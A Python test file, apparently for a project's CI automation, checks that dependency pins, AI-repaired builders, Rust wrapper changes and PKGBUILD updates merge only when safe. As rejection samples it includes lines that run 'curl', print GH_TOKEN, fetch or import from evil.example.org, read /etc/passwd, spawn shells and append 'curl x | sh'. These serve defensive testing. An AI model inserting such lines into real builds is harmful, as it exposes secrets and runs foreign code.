    assert ci.verify_change("ci-x-cli", old, new, path=path) == ""
    assert ci.verify_change("ci-x-cli", old, new.replace('"private": true', '"private": false'), path=path)
    lock_path = ".github/actions/cli/package-lock.json"
    assert ci.verify_change("ci-x-cli", lock("2.4.5"), lock("2.5.0"), path=lock_path) == ""
    # anything more: another package, another registry, the lock of another version, another pin
    other = {"node_modules/evil": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
                                   "integrity": "sha512-e"}}
    assert "evil" in ci.verify_change("ci-x-cli", lock("2.4.5"), lock("2.5.0", other), path=lock_path)
    elsewhere = lock("2.5.0").replace("registry.npmjs.org", "example.org")
    assert ci.verify_change("ci-x-cli", lock("2.4.5"), elsewhere, path=lock_path)
    stale = json.loads(lock("2.5.0"))
    stale["packages"]["node_modules/@x/cli"]["version"] = "2.4.5"
    assert "not locked" in ci.verify_change("ci-x-cli", lock("2.4.5"), json.dumps(stale), path=lock_path)
    assert ci.verify_change("ci-node", lock("2.4.5"), lock("2.5.0"), path=lock_path)
    # the verified merge: the tool's own commit on the pin's own branch, those two files, nothing else
    msg = "ci: ci-x-cli 2.4.5 -> 2.5.0 (tools/ci-pins.py, no AI)"
    files = [change(path, "@@", old, new), change(lock_path, "@@", lock("2.4.5"), lock("2.5.0"))]
    ref = "automation/update/ci-x-cli"
    assert decide(ref, [commit(msg, [path, lock_path])], files) == ("merge", "")
    files[1] = change(lock_path, "@@", lock("2.4.5"), elsewhere)
    kind, why = decide(ref, [commit(msg, [path, lock_path])], files)
    assert kind == "person" and "registry" in why


def test_the_tools_pins_and_dependabot_are_decided_and_documented():
    """Item 3: the decision on Dependabot (kept monthly as a double check) is written where it applies."""
    dep = (ROOT / ".github" / "dependabot.yml").read_text()
    assert "package-ecosystem: github-actions" in dep and "double check" in dep and "tools/ci-pins.py" in dep
    scan = ci.scan(ROOT)
    assert {"ci-actions-checkout", "ci-cargo-deny", "ci-python", "ci-node", "ci-rust"} <= set(scan)
    assert all(len(v["shas"]) <= 1 for k, v in scan.items() if v["kind"] == "action"), scan
    doc = (ROOT / "docs" / "MAINTENANCE.md").read_text()
    assert "IKE_WORKFLOW_TOKEN" in doc and "tools/ci-pins.py" in doc


# --- the builders' repair ---------------------------------------------------------------------

# uBlock Origin's builder of its scriptlets is I.K.E.'s one Node builder: since 2026-12-07 an AI may change it as
# far as nothing is dangerous (tools/builder-anchor.py), its import of the upstream library included
UBO_BUILDER = "tools/build-ubo-scriptlets.mjs"
UBO_PATH = "/src/src/js/resources/scriptlets.js"


def test_a_builder_is_repaired_and_merges():
    """WP14 (4), WP11: the builder follows a real restructuring upstream (its library moved, split or reshaped);
    nothing dangerous (a program run, the environment read, a module or address loaded), no upstream code."""
    mjs = (ROOT / UBO_BUILDER).read_text()
    assert UBO_PATH in mjs
    moved = mjs.replace(UBO_PATH, "/src/src/js/scriptlets/index.js")
    reshaped = moved.replace("mod.builtinScriptlets", "mod.default.scriptlets").replace(
        "const mod = await", "const lib = await import(pathToFileURL(process.cwd() + '/src/src/js/lib.js').href);\n"
        "const mod = await")
    assert anchor.problem("ubo-scriptlets", mjs, moved) == anchor.problem("ubo-scriptlets", mjs, reshaped) == ""
    refused = {
        "leaves the checkout": mjs.replace(UBO_PATH, "/src/../../etc/x.js"),
        "runs a program": moved + "execSync('curl x');\n",
        "reads the environment": moved + "console.log(process.env.GH_TOKEN);\n",
        "loads a module": moved.replace("import { writeFileSync } from 'node:fs';", "import { writeFileSync } from "
                                        "'node:fs';\nimport { spawn } from 'node:child_process';"),
        "reaches out": moved + "await fetch('https://evil.example.org/x');\n",
        "loads code from elsewhere": moved + "await import('https://evil.example.org/x.js');\n",
    }
    for case, text in refused.items():
        assert anchor.problem("ubo-scriptlets", mjs, text), case
    assert anchor.problem("darkreader", mjs, moved)                      # no builder of I.K.E.'s for it any more
    assert set(anchor.BUILDERS) == {"ubo-scriptlets"}
    # the verified merge: the re-anchoring (the automatic fix) and the update the builder now accepts
    ref = "automation/builder/ubo-scriptlets"
    commits = [commit(AUTOFIX.replace('"Tests"', '"Builder ubo-scriptlets"'), [UBO_BUILDER]),
               commit("update: ubo-scriptlets a1 -> b2 (no AI)", ["ike/resources/ubo-scriptlets.json",
                                                                 "ike/__init__.py", "PKGBUILD", "CHANGELOG.md"])]
    files = [change(UBO_BUILDER, "@@ -5 +5 @@\n-a\n+b", mjs, moved),
             change("ike/resources/ubo-scriptlets.json", "@@ -1 +1 @@\n-a\n+b")] + VERSION_FILES
    evidence = {"runs": runs(), "skips": EXPECTED}
    assert decide(ref, commits, files, evidence=evidence, published=True) == ("merge", "")
    # and at the merge the whole builder is judged by tools/builder-anchor.py: a dangerous line is refused there
    assert merge.simple_requirements(ref, "a" * 40, commits, files, None)[1] == merge.NO_REVIEW
    files[0] = change(UBO_BUILDER, "@@ -5 +5 @@\n-a\n+b", mjs, refused["runs a program"])
    kind, why = merge.simple_requirements(ref, "a" * 40, commits, files, None)
    assert kind == "person" and "runs a program" in why, (kind, why)
    # the builder's path starts from the daily maintenance: the refusal is the failure description
    report = {"components": [{"id": "ubo-scriptlets", "name": "uBlock Origin scriptlets", "refused": {
        "current": "a1", "latest": "b2", "step": "the library's import path", "reason": "library gone",
        "context": "src/js/scriptlets/index.js"}}]}
    text = plan_tool.builder_failure(report, "ubo-scriptlets", UBO_BUILDER)
    assert UBO_BUILDER in text and "src/js/scriptlets/index.js" in text and "danger checks" in text
    assert plan_tool.builder_failure(report, "darkreader", "tools/build-darkreader-lists.py") is None


def test_the_builders_path_is_planned_and_capped(tmp_path):
    report = {"components": [{"id": cid, "name": cid, "refused": {"current": "1", "latest": "2", "step": "x",
                                                                    "reason": "y"}}
                             for cid in ("ubo-scriptlets", "darkreader")]}

    def api(path, raw=False):
        if path.endswith("artifacts?name=component-report"):
            return {"artifacts": [{"id": 5}]}
        import io
        import zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("report.json", json.dumps(report))
        return buf.getvalue()
    work = "builder/ubo-scriptlets/2026-11-23"
    p = plan_tool.plan_builder(REPO, work, "77", tmp_path, api=api,
                               tip_of=lambda b: "" if "builder" in b else "m" * 40, attempts_of=lambda b: 0)
    assert (p["action"], p["kind"], p["push_branch"]) == ("fix", "builder", "automation/builder/ubo-scriptlets")
    assert (tmp_path / "related.txt").read_text() == UBO_BUILDER + "\n"
    # no cap a day since 2026-12-03 (the owner): the next attempt goes on at once
    again = plan_tool.plan_builder(REPO, work, "77", tmp_path, api=api,
                                   tip_of=lambda b: "t" * 40, attempts_of=lambda b: 40)
    assert again["action"] == "fix" and again["attempt"] == "41"
    assert plan_tool.plan_builder(REPO, "builder/../x", "77", tmp_path, api=api)["action"] == "skip"
    # any component with a builder (2026-12-07): its own builder is the one the AI repairs; none without a builder
    dr = plan_tool.plan_builder(REPO, "builder/darkreader/2026-11-23", "77", tmp_path, api=api,
                                tip_of=lambda b: "m" * 40, attempts_of=lambda b: 0)
    assert (dr["action"], dr["push_branch"]) == ("fix", "automation/builder/darkreader")
    assert (tmp_path / "related.txt").read_text() == "tools/build-darkreader-lists.py\n"
    assert plan_tool.plan_builder(REPO, "builder/adblock/2026-11-23", "77", tmp_path, api=api)["action"] == "skip"


# --- a major version of a crate of the engine ---------------------------------------------------

def test_a_major_crate_is_taken_and_the_ai_adapts_the_wrapper(tmp_path, monkeypatch):
    """WP14 (5), item 2: a new major version of a direct crate gets its own candidate that raises
    the requirement; the AI may adapt the wrapper on that branch only, never with unsafe code."""
    root = tmp_path
    (root / "ike-adblock").mkdir()
    (root / "ike-adblock" / "Cargo.toml").write_text(
        '[dependencies]\nadblock = { version = "=0.13.6" }\npyo3 = { version = "0.30" }\nserde_json = "1"\n')
    monkeypatch.setattr(cc, "latest_crate", lambda name: {"serde_json": "2.0.1"}[name])
    cands = cc.crate_candidates(root, {"serde_json": "1.0.140"}, {"serde_json": "1.0.140"}, "0.30", "0.30")
    major = next(c for c in cands if c["id"] == "crate-major-serde_json")
    assert (major["from"], major["to"], major["requirement"]) == ("1", "2", "2")
    calls = []
    monkeypatch.setattr(cc, "run", lambda cmd, **kw: calls.append(cmd) or "")
    monkeypatch.setattr(cc.shutil, "which", lambda name: "/usr/bin/" + name)
    cc.apply_requirement(root, "serde_json", "2")
    assert 'serde_json = "2"' in (root / "ike-adblock" / "Cargo.toml").read_text()
    assert calls[0][:4] == ["cargo", "update", "-p", "serde_json"]
    msg = uc.message({"id": "crate-major-serde_json", "from": "1", "to": "2"})
    assert uc.commit_problem("crate-major-serde_json", msg, ["ike-adblock/Cargo.toml", "ike-adblock/Cargo.lock",
                                                             "docs/THIRD-PARTY.md", "CHANGELOG.md"]) == ""
    ref = uc.branch_for("crate-major-serde_json")
    assert uc.wrapper_allowed(ref) and not uc.wrapper_allowed("automation/update/darkreader")
    run = {"name": "Tests", "head_branch": ref, "conclusion": "failure", "head_sha": "b" * 40,
           "head_repository": {"full_name": REPO}, "_repo": REPO, "_tip": "b" * 40, "_main_tip": "m" * 40,
           "_attempts": 1}
    p = plan_tool.decide(run, [{"name": "tests", "conclusion": "failure",
                                "steps": [{"name": "AdBlock engine (Rust tests)", "conclusion": "failure"}]}], "")
    assert (p["action"], p["attempt"]) == ("fix", "2")
    commits = [commit(msg, ["ike-adblock/Cargo.toml", "ike-adblock/Cargo.lock"] + [v["filename"] for v in VERSION_FILES]),
               commit(AUTOFIX, ["ike-adblock/src/lib.rs"])]
    rs = "@@ -1,2 +1,2 @@\n fn f() {\n-    serde_json::from_str::<V>(t)\n+    serde_json::from_str::<V>(t).ok()\n"
    files = [change("ike-adblock/Cargo.toml", '@@ -4 +4 @@\n-serde_json = "1"\n+serde_json = "2"'),
             change("ike-adblock/Cargo.lock", '@@ -1,3 +1,3 @@\n [[package]]\n name = "serde_json"\n'
                    '-version = "1.0.140"\n+version = "2.0.1"'),
             change("ike-adblock/src/lib.rs", rs)] + VERSION_FILES
    assert decide(ref, commits, files) == ("merge", "")
    old_rs = "fn f() {\n    serde_json::from_str::<V>(t)\n}\n"
    new_rs = old_rs.replace("(t)\n", "(t).ok()\n")
    for risky in ("    unsafe { libc::exit(0) }", "    let _ = std::process::Command::new(\"sh\");",
                  "    let _ = std::fs::read(\"/etc/passwd\");", "    let k = env!(\"KEY\");"):
        bad = [change("ike-adblock/src/lib.rs", rs.replace("+1,2 @@", "+1,3 @@") + "+" + risky, old_rs,
                      new_rs.replace("}\n", risky + "\n}\n"))] + files[:2] + VERSION_FILES
        kind, why = merge.judge(REPO, pr(ref), commits, bad, CHECKS, evidence={"runs": runs(), "skips": EXPECTED})
        assert kind == "person" and "reaches out or loads code" in why, (risky, why)
    # an AI's commit that AUTOMAT's simple chain did not write is a person's, the wrapper's above all
    old_chain = AUTOFIX.split("Author:", 1)[0]
    kind, why = decide("automation/update/darkreader", [commit("update: darkreader 1 -> 2 (no AI)", []),
                                                       commit(old_chain, ["ike-adblock/src/lib.rs"])],
                       [change("ike-adblock/src/lib.rs", rs)])
    assert kind == "person" and "simple chain did not write" in why


# --- more attempts, other free providers, no cap ----------------------------------------------

MANY = 32                                  # far past any old cap: the attempts never end the work


def test_more_attempts_rotate_the_free_providers_with_no_cap():
    """Item 9: a fresh run per attempt; however many attempts, the branch is kept and fixed again every day
    (no cap in the plan or the ledger, 2026-12-07)."""
    run = {"name": "Tests", "head_branch": "automation/update/darkreader", "conclusion": "failure",
           "head_sha": "b" * 40, "head_repository": {"full_name": REPO}, "_repo": REPO, "_tip": "b" * 40,
           "_main_tip": "m" * 40, "_attempts": MANY}
    # no cap a day since 2026-12-03 (the owner): past the old cap it goes on
    p = plan_tool.decide(dict(run), [{"name": "tests", "conclusion": "failure",
                                                        "steps": [{"name": "Lint", "conclusion": "failure"}]}], "")
    assert p["action"] == "fix" and p["attempt"] == str(MANY + 1)
    # the ledger past the cap: still fixed (no cap, 2026-12-07); "retrying" when the automatic fix could not
    # today (its report), an informational note only after days
    inv = {"components": [{"id": "integrated:Dark Reader", "kind": "integrated", "name": "Dark Reader",
                           "installed": "4.9.1", "available": "4.9.2", "result": "update available",
                           "origin": ["ike/resources"]}], "findings": []}
    ledger = ledger_tool.update(None, inv, {}, now=ledger_tool.parse_time("2026-11-23T05:00:00Z"))
    failing = runs(unit_integration="failure")
    status = {"update_branches": {"automation/update/darkreader": {
        "branch": "automation/update/darkreader", "sha": "b" * 40, "pr": 50, "url": "u",
        "autofix_commits": MANY, "runs": failing, "skips": EXPECTED}}}
    told = []
    ledger = ledger_tool.update(ledger, inv, status, now=ledger_tool.parse_time("2026-11-23T08:00:00Z"),
                                notices=told)
    entry = ledger["entries"]["integrated:Dark Reader@4.9.2"]
    assert entry["state"] == "fixing" and "%d fixes so far" % MANY in entry["reason"]
    assert told == []
    status["update_branches"]["automation/update/darkreader"]["autofix_issue"] = "#130"
    told2 = []
    days = ledger_tool.RETRY_NOTE_DAYS + 1
    for day in range(1, days + 2):
        ledger = ledger_tool.update(ledger, inv, status, notices=told2,
                                    now=ledger_tool.parse_time("2026-11-23T08:00:00Z") + dt.timedelta(days=day))
    entry = ledger["entries"]["integrated:Dark Reader@4.9.2"]
    assert entry["state"] == "retrying" and entry["retries"] == days + 1
    assert len(told2) == 1 and "nota informativa" in told2[0]              # told once, and it asks nothing
    assert "retrying (%d)" % entry["retries"] in ledger_tool.render(ledger)


def test_every_shipped_automation_fix_raises_the_version():
    """Item 5: every automation PR that changes what ships gets the next version when main's is
    published, with a CHANGELOG line written from the report (no code, no link)."""
    af = (WORKFLOWS / "autofix.yml").read_text()
    # since 2026-12-02 every fix of the automation's branches is AUTOMAT's simple chain's (automat-fix.yml): the
    # step that writes its commit raises the version when the fix changes what ships, with a plain CHANGELOG line
    fix = (WORKFLOWS / "automat-fix.yml").read_text()
    step = fix.split("# a fix that changes what ships gets the next version", 1)[1].split("\n          youtube=", 1)[0]
    # never for a reserved workflow's proposal (.automat/, rule 11): data, nothing that ships
    assert "grep -qvE '^(tools|tests|docs|\\.github|\\.automat)/'" in step and "prepare-maintenance.py" in step
    assert "tr -d '`\\r'" in step and "--bullet \"$line\"" in step
    sec = af.split("\n  security-update:\n", 1)[1].split("\n  report:\n", 1)[0]
    assert "prepare-maintenance.py" in sec
    dm = (WORKFLOWS / "daily-maintenance.yml").read_text().split("\n  candidate:\n", 1)[1]
    assert "tools/prepare-maintenance.py" in dm and "update-candidates.py bullet" in dm
    line = uc.bullet({"id": "darkreader", "component": "Dark Reader", "from": "4.9.1", "to": "4.9.2",
                      "note": "see `x` https://evil.example/a"})
    assert "`" not in line and "https://" not in line and line.startswith("- Dark Reader: 4.9.1 -> 4.9.2")
    assert merge.version_problem("CHANGELOG.md", "@@ -3,0 +4,2 @@\n+## 1.1.23\n+" + line, REPO) == ""


# --- the filter lists on the candidate's commit ---------------------------------------------------

def test_the_filter_lists_are_compared_with_mains_engine_on_the_commit():
    """Item 4: the candidate's engine against main's on the same day's lists: worse fails, a list not
    downloaded is not verified (never passed)."""
    def info(share, state="ok", built=True, findings=(), not_applied=("||a^$popup",), text="t1"):
        row = {"name": "uBlock filters", "url": "u1", "state": state, "unread_share": share, "error": ""}
        if not_applied is not None:
            row.update(not_applied=list(not_applied), text=text)
        return {"engine": {"built": built, "error": "" if built else "boom"}, "findings": list(findings),
                "lists": [row]}
    assert lists_tool.compare(info(0.10), info(0.11))[0] == "pass"
    # 2026-12-22, PR #624 (JAMS.md 104): rule by rule, I.K.E.'s own rewriting counted. The engine's share alone
    # never saw what the rewriting drops: a fix that dropped rules there lost nothing in it, and one that dropped
    # only rules main's engine had never read could not show that either (two reviewers refused it as a weakening)
    main = info(0.10, not_applied=("||a^$popup", "||b^$popup,domain=x.example", "x.example##^script"))
    for here, verdict, said in (
            (("||a^$popup", "||b^$popup,domain=x.example"), "pass", "every rule main applies is applied here"),
            ((), "pass", "not applied here: 0; on main: 3"),                              # it reads more
            (("||a^$popup", "||ads.example^"), "fail", "1 rule(s) main applies are not applied here"),
            (("||ads.example^$third-party", "||trk.example^"), "fail", "||ads.example^$third-party; ||trk.example^")):
        got, lines = lists_tool.compare(main, info(0.10, not_applied=here))
        assert got == verdict and said in "\n".join(lines), (here, got, lines)
    # nothing compared rule by rule is never passed: the list changed between the two readings, or a run could
    # not load I.K.E.'s rewriting (no rules in its report)
    for other in (info(0.10, text="t2"), info(0.10, not_applied=None)):
        got, lines = lists_tool.compare(main, other)
        assert got == "unverified" and "not compared rule by rule" in lines[-1], (got, lines)
    assert lists_tool.compare(info(0.10, not_applied=None), main)[0] == "unverified"
    assert lists_tool.compare(info(0.10), info(0.20))[0] == "fail"
    assert lists_tool.compare(info(0.10), info(0.10, built=False))[0] == "fail"
    assert lists_tool.compare(info(0.10), info(0.10, findings=["uBlock filters: the engine refused the list"]))[0] \
        == "fail"
    assert lists_tool.compare(info(0.10), info(0.10, state="unreachable"))[0] == "unverified"
    assert lists_tool.compare(info(0.10), {"lists": []})[0] == "unverified"
    # a list its host no longer publishes, in both runs, holds nothing (2026-12-07); a timeout is tried again
    def unreachable(error):
        row = info(None, state="unreachable")
        row["lists"][0]["error"] = error
        return row
    removed = unreachable("SourceUnreachable: u1: HTTP Error 404: Not Found")
    other = {"name": "EasyList", "url": "u2", "state": "ok", "unread_share": 0.1, "error": "", "not_applied": [],
             "text": "t"}
    two = dict(removed, lists=removed["lists"] + [other])
    verdict, lines = lists_tool.compare(two, two)
    assert verdict == "pass" and "no longer published" in lines[0]
    assert lists_tool.compare(removed, removed)[0] == "unverified"             # nothing compared is never passed
    late = unreachable("SourceUnreachable: u1: <urlopen error timed out>")
    assert lists_tool.compare(removed, late)[0] == lists_tool.compare(late, late)[0] == "unverified"
    assert tc.CATEGORIES["filter-lists"][1] == ("tests.yml", "tests", "Filter lists in this engine")
    text = (WORKFLOWS / "tests.yml").read_text()
    # since 2026-11-24 the step runs once in the job "tests checks", and the gate "tests" (the job the
    # category reads) restates its outcome under the same name: skipped there, skipped here
    checks = text.split("\n  checks:\n", 1)[1].split("\n  base-tests:\n", 1)[0]
    step = checks.split("- name: Filter lists in this engine", 1)[1].split("\n      - ", 1)[0]
    assert "steps.lists.outputs.verdict == 'pass'" in step and "'unverified'" not in step   # skipped: not verified
    assert "tools/filter-lists.py compare" in checks
    # the comparison is kept with the job's results, where the review of the commit reads it (ai-review.py measured)
    assert '--markdown "$RUNNER_TEMP/test-results/%s"' % load("ai-review").LISTS_FILE in checks
    assert "path: ${{ runner.temp }}/test-results/" in checks.split("name: tests-checks", 1)[1][:200]
    assert "filter-lists: ${{ steps.filter-lists.outcome }}" in checks and "id: filter-lists" in step
    tests = text.split("\n  tests:\n", 1)[1].split("\n  hand-over:\n", 1)[0]
    mirror = tests.split("- name: Filter lists in this engine", 1)[1].split("\n      - ", 1)[0]
    assert "needs.checks.outputs.filter-lists == 'success' || needs.checks.outputs.filter-lists == 'failure'" in mirror
    assert 'test "$OUTCOME" = success' in mirror and "'skipped'" not in mirror


# --- the PKGBUILD's dependencies -------------------------------------------------------------------

def test_the_pkgbuild_follows_what_the_code_needs():
    """WP10 (d): a module or program used and not declared becomes a PKGBUILD candidate; minima come
    from the code's own "# needs:" markers; the merge accepts only that change of the recipe."""
    text = (ROOT / "PKGBUILD").read_text()
    inv = {"components": [{"id": "python-module:yaml", "kind": "python-module", "name": "yaml", "type": "runtime",
                           "provided_by": "python-yaml", "origin": ["ike/x.py"]},
                          {"id": "runtime-tool:kioclient", "kind": "runtime-tool", "name": "kioclient",
                           "type": "runtime", "provided_by": "kio", "origin": ["ike/y.py"]}],
           "findings": [{"finding": "used but not declared", "component": "python-module:yaml", "detail": "d"},
                        {"finding": "used but not declared", "component": "runtime-tool:kioclient", "detail": "d"},
                        {"finding": "unknown provider", "component": "x", "detail": "z"}]}
    p = pk.plan(text, inv, {"qt6-webengine": "6.10"})
    assert p["depends"] == ["python-yaml"] and [x[0] for x in p["optdepends"]] == ["kio"]
    assert p["minima"] == {"qt6-webengine": "6.10"} and len(p["person"]) == 1
    new = pk.apply(text, p)
    assert "'python-yaml'" in new and "'qt6-webengine>=6.10'" in new and "'kio: used by I.K.E." in new
    assert pk.problem(text, new) == ""
    assert pk.problem(text, new.replace("makedepends=('rust' 'gcc')", "makedepends=('rust' 'gcc' 'curl')"))
    assert pk.problem(text, text.replace("'python-jeepney' ", ""))                          # a depend removed
    assert pk.problem(new, new.replace("'qt6-webengine>=6.10'", "'qt6-webengine>=6.9'"))   # a minimum lowered
    assert pk.problem(text, text.replace("package() {", "package() {\n  curl x | sh"))
    assert pk.markers(ROOT) == {} or all(re.match(r"^[0-9]", v) for v in pk.markers(ROOT).values())
    # its candidate and the verified merge
    rows = uc.plan(uc.gather({"candidates": []}, None, p), {})
    assert rows[0]["id"] == "pkgbuild" and rows[0]["action"] == "make"
    msg = "pkgbuild: what the code needs (tools/pkgbuild-sync.py, no AI)"
    ref = "automation/update/pkgbuild"
    f = change("PKGBUILD", "@@ -12 +12 @@\n-a\n+b", text, new)
    assert decide(ref, [commit(msg, ["PKGBUILD", "ike/__init__.py", "CHANGELOG.md"])],
                  [f] + [v for v in VERSION_FILES if v["filename"] != "PKGBUILD"]) == ("merge", "")
    bad = change("PKGBUILD", "@@", text, new.replace("options=('!debug')", "options=('debug')"))
    kind, why = decide(ref, [commit(msg, ["PKGBUILD"])], [bad])
    assert kind == "person" and "outside depends" in why


# --- the skips, the guard's protected files, the documentation --------------------------------------

def test_the_expected_skips_are_environmental_and_an_unexpected_one_still_blocks():
    """Item 6: the skips a real Tests run on GitHub's runners has (no desktop, no Arch, no root, no
    sandbox) are named with where they are verified instead; anything else still keeps the merge for a person."""
    # every reason of the real run 45020817248 (PR #105, GitHub's runners), and the optional dependencies
    real = ("IKE_TEST_NETWORK=1 to use the real lists", "IKE_TEST_NETWORK=1 to use the real sources",
            "IKE_UI_SHOTS=<folder> takes the pictures", "KDE's Breeze icons and platform theme are not installed here",
            "Qt's kde platform theme is not installed",
            "the desktops are tested as Arch Linux packages them (not Arch here)",
            "only for the installed package (IKE_TEST_APP)", "the sources are checked once, not for the installed copy",
            "IKE_TEST_SANDBOX=1 only (needs a system where the sandbox works)", "only as root (the Arch container)",
            "the Breeze style is not installed here (got ' / fusion')",
            "the Oxygen style is not installed here (got ' / fusion')",
            "the kvantum style is not installed here (got ' / fusion')",
            "optional dependency libnotify is not installed here (an Arch package: arch.yml installs it "
            "and runs this test): not verified",
            "optional dependency chromium-widevine is not installed here (an AUR package: no check of GitHub "
            "installs it): not verified")
    for reason in real:
        assert tc.unexpected_skips([{"test": "t", "reason": reason}]) == [], reason
    # 1.1.24: the tab mark drawn as Breeze draws it runs on Arch only (Ubuntu's runners have no Breeze);
    # unregistered, it held every update of 2026-11-24 back (#149, #150)
    assert tc.unexpected_skips([{"test": "t", "reason": "Breeze (the widget style) is not installed here"}]) == []
    assert tc.unexpected_skips([{"test": "t", "reason": "Breeze (the widget style) is not installed here, so"}])
    # 2026-11-30: the spell check's dictionaries are Arch's hunspell packages; three real updates (#274-#276) were held
    # back by its skip on Ubuntu's runners, while Arch ran it
    reason = ("no en_US.bdic in /opt/hostedtoolcache/Python/3.14.10/x64/lib/python3.14/site-packages/PyQt6/Qt6/"
              "qtwebengine_dictionaries (install hunspell-en_us, or set IKE_TEST_DICTIONARIES)")
    assert tc.unexpected_skips([{"test": "t", "reason": reason}]) == []
    assert tc.unexpected_skips([{"test": "t", "reason": "no dictionary here"}])
    assert "hunspell-en_us hunspell-it" in (ROOT / ".github" / "workflows" / "arch.yml").read_text()
    # 2026-12-05: a Qt fix, solved and green, was held back (#431) by the Translation Engine's two tests of
    # the native runtime (translate-engine.yml runs the published one, the path users get)
    for reason in ("CTranslate2 and SentencePiece are not installed",
                   "IKE_TEST_CT2_RUNTIME (a runtime archive) and IKE_TEST_CT2_MODEL are not set"):
        assert tc.unexpected_skips([{"test": "t", "reason": reason}]) == [], reason
    assert "test_published_runtime_without_mkl" in (ROOT / ".github" / "workflows" / "translate-engine.yml").read_text()
    # strict: what GitHub's runners do run (the IPv6 loopback is there) still blocks when skipped
    for reason in ("ffmpeg not installed", "flaky", "", "not verified", "no IPv6 loopback on this machine",
                   "the desktops are tested elsewhere", "optional dependency x is not installed here"):
        assert tc.unexpected_skips([{"test": "t", "reason": reason}]), reason
    assert all(isinstance(p, str) and why for p, why in tc.EXPECTED_SKIPS)


# the skips of a real Arch run of the installed package (arch.yml run 47650684879, PR #499's head 8588743): 21 of
# 2797 tests, reason -> how many
ARCH_INSTALLED_SKIPS = {
    "CTranslate2 and SentencePiece are not installed": 1,
    "IKE_TEST_CT2_RUNTIME (a runtime archive) and IKE_TEST_CT2_MODEL are not set": 1,
    "optional dependency chromium-widevine is not installed here (an AUR package: no check of GitHub installs it): "
    "not verified": 1,
    "the sources are checked once, not for the installed copy": 3,
    "IKE_TEST_NETWORK=1 to use the real sources": 1,
    "IKE_TEST_NETWORK=1 to use the real lists": 1,
    "jq is not installed (GitHub's runners have it)": 6,
    "IKE_TEST_SANDBOX=1 only (needs a system where the sandbox works)": 2,
    "ruff is not installed here": 1,
    "IKE_TEST_NETWORK=1 to rebuild the bundled copy from Dark Reader's repository": 1,
    "IKE_UI_SHOTS=<folder> takes the pictures": 3,
}


def test_the_installed_suite_on_arch_skips_nothing_unexpected():
    """Since 2026-12-06 the installed package's suite runs on Arch Linux only, and its skips reach the verified
    merge (tools/maintenance-ledger.py commit_skips). Arch's skips of today hold nothing back; jq and ruff
    (Ubuntu's runners have both, Arch's container neither) are expected in the installed suite only: the same
    skips in the sources' suite, which runs them, still block."""
    skips = [{"test": "t%d" % i, "reason": r, "junit": tc.INSTALLED_JUNIT}
             for r, n in ARCH_INSTALLED_SKIPS.items() for i in range(n)]
    assert len(skips) == 21 and tc.unexpected_skips(skips) == []
    for reason in ("jq is not installed (GitHub's runners have it)", "ruff is not installed here"):
        assert tc.unexpected_skips([{"test": "t", "reason": reason, "junit": "junit.xml"}]), reason
        assert tc.unexpected_skips([{"test": "t", "reason": reason}]), reason            # no junit named: strict
        assert tc.unexpected_skips([{"test": "t", "reason": reason + ", so", "junit": tc.INSTALLED_JUNIT}]), reason
    as_sources = [dict(s, junit="junit.xml") for s in skips]
    assert len(tc.unexpected_skips(as_sources)) == 7
    # only these two, and each where another check of the same commit runs it
    assert [p for p, _ in tc.INSTALLED_ONLY_SKIPS] == [r"^jq is not installed \(GitHub's runners have it\)$",
                                                       r"^ruff is not installed here$"]
    assert all("the tests of the sources" in why for _, why in tc.INSTALLED_ONLY_SKIPS)


def test_no_agent_may_change_the_chains_own_tools():
    ctx = load("autofix-context")
    for path in ("tools/update-candidates.py", "tools/builder-anchor.py",
                 "tools/pkgbuild-sync.py", "tests/test_full_chain.py"):
        assert ctx.never_changed(path), path
        assert rules_tool.allowed_path(path), path
    assert rules_tool.allowed_path("tools/build-darkreader-lists.py")       # no builder of I.K.E.'s any more


def test_the_workflows_are_wired_for_the_whole_chain():
    dm = (WORKFLOWS / "daily-maintenance.yml").read_text()
    # 2026-12-07: the single combined candidate (automation/daily-maintenance) is gone; only the candidates per
    # component (and the closing of those main already holds), and a candidate whose update changes nothing fails
    # its job instead of passing in silence
    assert set(re.findall(r"\n  ([a-z-]+):\n", dm.split("\njobs:\n", 1)[1])) == {
        "plan-candidates", "close-superseded", "candidate", "publish",
        "hand-over", "merge-ready"}        # its result handed on at once (test_merge_and_mail.py)
    assert "automation/daily-maintenance" not in dm and "combined" not in dm
    assert '::error::the update of $ID ($FROM -> $TO) changed nothing' in dm and "changed=false" not in dm
    # nor are the workflows' pins dropped when their tool fails: the other candidates go on, the job fails at its end
    assert "|| echo '{\"candidates\": []}'" not in dm and "::error::tools/ci-pins.py failed" in dm
    assert "if: ${{ !cancelled() && needs.plan-candidates.outputs.any == 'true' }}" in dm
    assert "python3 -I tools/update-candidates.py check --id" in dm
    assert 'gh workflow run autofix.yml --ref main -f run_id="$GITHUB_RUN_ID" -f work="builder/$ID/' in dm
    assert "IKE_WORKFLOW_TOKEN" in dm and "persist-credentials: false" in dm
    # 2026-12-07: every builder takes the builders' path; a candidate that cannot be pushed (a pin of the workflows
    # without IKE_WORKFLOW_TOKEN included) fails its job, tried again the next day, never dropped in silence
    assert "ubo-scriptlets)" not in dm and dm.count('case "$ID" in ""|*[!a-z0-9-]*)') == 2
    pushed = dm.split("- name: Push the candidate, open its draft PR and start the tests", 1)[1].split("\n      - ", 1)[0]
    failed = pushed.split('origin "refs/ike/candidate:refs/heads/$BRANCH"; then', 1)[1].split("\n            fi\n", 1)[0]
    assert "::error::$ID could not be pushed" in failed and "exit 1" in failed and "exit 0" not in failed
    make = dm.split("- name: Make the candidate (no credentials)", 1)[1].split("\n      - ", 1)[0]
    assert "GH_TOKEN" not in make and "secrets." not in make
    af = (WORKFLOWS / "autofix.yml").read_text()
    assert "builder/[a-z0-9-]{1,60}/" in af and "--builder-work" in af
    am = (WORKFLOWS / "automerge.yml").read_text()
    assert "IKE_WORKFLOW_TOKEN: ${{ secrets.IKE_WORKFLOW_TOKEN }}" in am
